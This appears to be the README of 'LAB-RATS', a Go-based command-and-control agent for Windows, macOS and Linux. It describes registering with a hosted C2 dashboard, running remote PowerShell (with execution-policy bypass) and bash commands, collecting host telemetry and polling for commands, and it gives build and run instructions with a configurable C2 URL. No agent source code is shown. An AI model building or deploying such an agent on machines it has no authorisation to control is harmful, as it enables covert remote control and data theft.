# LAB-RATS Cross-Platform Desktop Agent (Windows / macOS / Linux)

A lightweight, zero-dependency, native C2 agent written in **Go (Golang)** for Windows, macOS, and Linux targets.

---

## Capabilities
- **Cross-Platform Stealth Uplink**: Automatically registers as a target (`WINDOWS`, `DARWIN`/`MACOS`, or `LINUX`) on your C2 dashboard (`https://lab-rats.onrender.com`).
- **Remote Execution Engine**:
  - **Windows**: Executes PowerShell and CMD commands (`powershell.exe -NoProfile -ExecutionPolicy Bypass`).
  - **macOS / Linux**: Executes native Bash & Zsh shell commands (`/bin/bash -c`).
- **File System Manager**: Lists active working directory, file names, and file sizes.
- **Hardware Telemetry**: Collects Hostname, Username, OS Version, Architecture, Local IP, and Working Directory.
- **C2 Long-Polling Tunnel**: Communicates with C2 server endpoints (`/checkin` and `/tunnel-poll`) to receive commands and send back terminal execution output.

---

## Compiled Binaries (`dist/`)

Run `./build.sh` to compile standalone executables for all platforms:

| Target Platform | Binary File Name | Executable Format |
|---|---|---|
| **Windows x64** | `dist/labrats-agent-windows-x64.exe` | Windows `.exe` |
| **macOS Apple Silicon (M1/M2/M3/M4)** | `dist/labrats-agent-mac-arm64` | Mach-O 64-bit arm64 |
| **macOS Intel** | `dist/labrats-agent-mac-x64` | Mach-O 64-bit x86_64 |
| **Linux x64** | `dist/labrats-agent-linux-x64` | ELF 64-bit x86_64 |

---

## How to Build

### 1. Build for Default C2 Webhook URL (`https://lab-rats.onrender.com`)
```bash
cd desktop-agent
./build.sh
```

### 2. Build for Custom C2 Webhook URL
```bash
cd desktop-agent
./build.sh https://your-c2-server.onrender.com
```

---

## How to Run

### On Windows
```cmd
labrats-agent-windows-x64.exe
```

### On macOS / Linux
```bash
chmod +x labrats-agent-mac-arm64
./labrats-agent-mac-arm64
```

### Override C2 Server URL at Runtime
```bash
C2_URL="https://your-custom-c2.onrender.com" ./labrats-agent-mac-arm64
```
